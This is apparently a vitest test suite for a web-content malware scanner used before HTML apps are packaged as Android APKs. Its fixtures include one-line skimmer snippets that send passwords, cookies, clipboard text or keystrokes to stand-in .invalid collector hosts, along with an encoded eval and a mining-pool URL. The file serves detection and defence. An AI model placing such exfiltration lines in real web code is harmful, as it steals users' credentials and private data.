/** Fixtures are inert: they use reserved .invalid/.example hosts and never run. */
import { generateKeyPairSync } from "node:crypto";
import { mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { resolveConfig, signException } from "@html2apk/core";
import { authorizeBuild, scan, toHtml, toText } from "@html2apk/scanner";

async function run(files: Record<string, string>, allowedOrigins: string[] = []) {
  const webRoot = await mkdtemp(path.join(tmpdir(), "h2a-scan-"));
  for (const [name, body] of Object.entries(files)) await writeFile(path.join(webRoot, name), body);
  const config = await resolveConfig({ schemaVersion: 1, app: { name: "T", packageId: "com.example.t" }, security: { allowedOrigins } });
  return scan({ webRoot, config });
}
const ids = async (files: Record<string, string>) => (await run(files)).findings.map((f) => f.ruleId);
const PW = `const p = document.querySelector("input[type=password]"); const v = p.value;`;

describe("detects", () => {
  it.each([
    ["JS-CREDENTIAL-EXFIL", `${PW} new Image().src = "https://collect.invalid/?d=" + v;`],
    ["JS-COOKIE-EXFIL", `fetch("https://collect.invalid", { method: "POST", body: document.cookie });`],
    ["JS-CLIPBOARD-EXFIL", `navigator.clipboard.readText().then(t => navigator.sendBeacon("https://collect.invalid", t));`],
    ["JS-KEYLOGGER", `document.addEventListener("keydown", e => fetch("https://collect.invalid?k=" + e.key));`],
    ["JS-ENCODED-EVAL", `eval(atob("Y29uc29sZS5sb2coMSk="));`],
    ["JS-CRYPTOMINER", `const pool = "stratum+tcp://pool.invalid:3333";`],
  ])("%s", async (rule, code) => {
    const report = await run({ "a.js": code });
    expect(report.findings.map((f) => f.ruleId)).toContain(rule);
    expect(report.verdict).toBe("rejected");
  });

  it("finds problems in inline scripts with the right line", async () => {
    const report = await run({ "index.html": `<p>\n<script>\nfetch("https://c.invalid", {body: document.cookie})\n</script>` });
    expect(report.findings[0]).toMatchObject({ ruleId: "JS-COOKIE-EXFIL", line: 3 });
  });
  it("rejects a password form sent over http", async () => {
    expect((await run({ "index.html": `<form action="http://x.invalid"><input type="password"></form>` })).verdict).toBe("rejected");
  });
  it("asks for review when a password form posts elsewhere", async () => {
    expect((await run({ "index.html": `<form action="https://x.invalid"><input type="password"></form>` })).verdict).toBe("manual_review");
  });
  it("flags hidden iframes and meta redirects", async () => {
    const found = await ids({ "index.html": `<iframe src="https://x.invalid" width="0"></iframe><meta http-equiv="refresh" content="0;url=https://y.invalid">` });
    expect(found).toEqual(expect.arrayContaining(["HTML-HIDDEN-IFRAME", "HTML-META-REDIRECT"]));
  });
});

describe("avoids false positives", () => {
  it.each([
    ["same-origin login", { "index.html": `<form action="/login" method="post"><input type="password"></form>` }],
    ["login fetch to own path", { "a.js": `${PW} fetch("/api/login", { method: "POST", body: v });` }],
    ["payment form on own path", { "index.html": `<form action="/pay"><input autocomplete="cc-number"></form>` }],
    ["ordinary API call", { "a.js": `fetch("https://api.example.invalid/items").then(r => r.json());` }],
    ["minified bundle", { "a.js": `!function(e,t){var n=e.a||Function("return this")();t(n)}({},function(o){o.k=1});` }],
    ["keyboard shortcuts", { "a.js": `addEventListener("keydown", e => { if (e.key === "Escape") close(); });` }],
    ["svg namespace", { "a.js": `document.createElementNS("http://www.w3.org/2000/svg", "svg");` }],
  ])("%s", async (_name, files) => {
    expect((await run(files as Record<string, string>)).verdict).toBe("passed");
  });
  it("trusts a declared origin for login, but not for a covert channel", async () => {
    const declared = ["https://api.example.invalid"];
    const ok = await run({ "a.js": `${PW} fetch("https://api.example.invalid/login", { body: v });` }, declared);
    expect(ok.verdict).toBe("passed");
    const covert = await run({ "a.js": `${PW} new Image().src = "https://api.example.invalid/?" + v;` }, declared);
    expect(covert.verdict).toBe("rejected");
  });
});

describe("verdicts and policy", () => {
  it("never passes an unparseable file", async () => {
    const report = await run({ "a.js": "this is not ( javascript" });
    expect(report.verdict).toBe("incomplete");
    expect((await authorizeBuild(report, { release: false })).allowed).toBe(false);
  });
  it("blocks a rejected project and says where to ask", async () => {
    const decision = await authorizeBuild(await run({ "a.js": `eval(atob("MQ=="))` }), { release: false });
    expect(decision.allowed).toBe(false);
    expect(decision.message).toContain("preciousadedokun.com.ng/contact");
  });
  it("honours a signed exception only for its project and rules", async () => {
    const keys = generateKeyPairSync("ed25519", { publicKeyEncoding: { type: "spki", format: "pem" }, privateKeyEncoding: { type: "pkcs8", format: "pem" } });
    const report = await run({ "a.js": `eval(atob("MQ=="))` });
    const token = (ruleIds: string[], projectHash = report.projectHash) => signException({
      type: "html2apk.scan-exception", version: 1, projectHash, policyVersion: report.policyVersion, ruleIds,
      issuedAt: new Date().toISOString(), expiresAt: new Date(Date.now() + 3_600_000).toISOString(), reason: "test",
    }, keys.privateKey);
    const decide = async (exception: string) => (await authorizeBuild(report, { release: true, exception, trustedKeys: [keys.publicKey] })).allowed;
    expect(await decide(token(["JS-ENCODED-EVAL"]))).toBe(true);
    expect(await decide(token(["JS-EVAL"]))).toBe(false);
    expect(await decide(token(["JS-ENCODED-EVAL"], "other"))).toBe(false);
  });
  it("escapes scanned content in reports", async () => {
    const report = await run({ "index.html": `<form action="http://x.invalid/<script>\u001b[2J"><input type=password></form>` });
    expect(toHtml(report)).not.toContain("<script>");
    expect(toText(report)).not.toContain("\u001b");
  });
});
